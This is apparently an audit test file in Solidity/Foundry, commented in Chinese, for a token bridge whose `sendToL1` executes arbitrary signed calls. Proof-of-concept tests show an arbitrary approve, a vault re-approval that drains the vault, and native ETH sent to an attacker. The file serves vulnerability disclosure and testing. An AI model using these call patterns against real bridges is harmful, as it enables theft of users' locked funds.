// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { Vm } from "forge-std/Vm.sol";
import { IERC20 } from "@openzeppelin/contracts/interfaces/IERC20.sol";

import { BridgeFixture } from "./base/BridgeFixture.t.sol";

/// @title I5 — bridge 只能把 vault 资金按 `transferFrom(vault → 指定收款人, amount)` 移动
/// @notice `sendToL1` 接受任意 `(target, value, data)` 三元组并原样 `call`，
///         签名一旦有效，执行面没有任何范围约束。
contract I5WithdrawalCallScope is BridgeFixture {
    // ---------------------------------------------------------------------
    // 正向断言：期望成立
    // ---------------------------------------------------------------------

    /// @dev 期望：签名授权的内容被限制为"从 vault 转账给收款人"。
    function test_I5_holds_withdrawalOnlyMovesVaultFundsToRecipient() public {
        _depositAs(user, userInL2, 10e18);

        bytes memory message =
            abi.encode(address(token), 0, abi.encodeCall(IERC20.approve, (attacker, 1e18)));
        (uint8 v, bytes32 r, bytes32 s) = signWithdrawalMessage(message, operator.key);

        vm.expectRevert();
        tokenBridge.sendToL1(v, r, s, message);
    }

    // ---------------------------------------------------------------------
    // 证伪：三条越界路径
    // ---------------------------------------------------------------------

    /// @dev 路径 A：签名被用来构造 `token.approve(attacker, amount)` —— 与提款语义无关。
    function test_I5_poc_signatureExecutesArbitraryApprove() public {
        _depositAs(user, userInL2, 10e18);

        bytes memory message =
            abi.encode(address(token), 0, abi.encodeCall(IERC20.approve, (attacker, 1e18)));
        (uint8 v, bytes32 r, bytes32 s) = signWithdrawalMessage(message, operator.key);

        tokenBridge.sendToL1(v, r, s, message);

        assertEq(token.allowance(address(tokenBridge), attacker), 1e18, "bridge granted arbitrary allowance");
    }

    /// @dev 路径 B：target 指向 vault 本体，调用其 onlyOwner 接口 `approveTo`，
    ///      把 vault 对任意第三方的授权开到无限 —— 攻击者可随后搬空金库。
    function test_I5_poc_signatureCanReapproveVaultToAttacker() public {
        _depositAs(user, userInL2, 10e18);
        uint256 locked = token.balanceOf(address(vault));

        bytes memory message =
            abi.encode(address(vault), 0, abi.encodeCall(vault.approveTo, (attacker, type(uint256).max)));
        (uint8 v, bytes32 r, bytes32 s) = signWithdrawalMessage(message, operator.key);

        tokenBridge.sendToL1(v, r, s, message);

        assertEq(token.allowance(address(vault), attacker), type(uint256).max, "vault approved attacker");

        // 攻击者无需任何进一步授权即可搬走全部锁定资金
        vm.prank(attacker);
        token.transferFrom(address(vault), attacker, locked);
        assertEq(token.balanceOf(attacker), locked, "vault drained through re-approval");
        assertEq(token.balanceOf(address(vault)), 0);
    }

    /// @dev 路径 C：`value` 字段不受约束，可用于把 bridge 持有的原生 ETH 打到任意地址。
    function test_I5_poc_signatureSpendsNativeValue() public {
        vm.deal(address(tokenBridge), 1 ether);

        bytes memory message = abi.encode(attacker, 1 ether, bytes(""));
        (uint8 v, bytes32 r, bytes32 s) = signWithdrawalMessage(message, operator.key);

        tokenBridge.sendToL1(v, r, s, message);

        assertEq(attacker.balance, 1 ether, "native value sent to arbitrary target");
        assertEq(address(tokenBridge).balance, 0);
    }
}
